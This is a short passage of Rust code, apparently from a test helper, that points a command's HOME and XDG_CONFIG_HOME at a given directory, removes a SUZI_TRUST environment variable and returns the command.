    cmd.env("HOME", &home)
        .env("XDG_CONFIG_HOME", &home)
        .env_remove("SUZI_TRUST");
    cmd
}
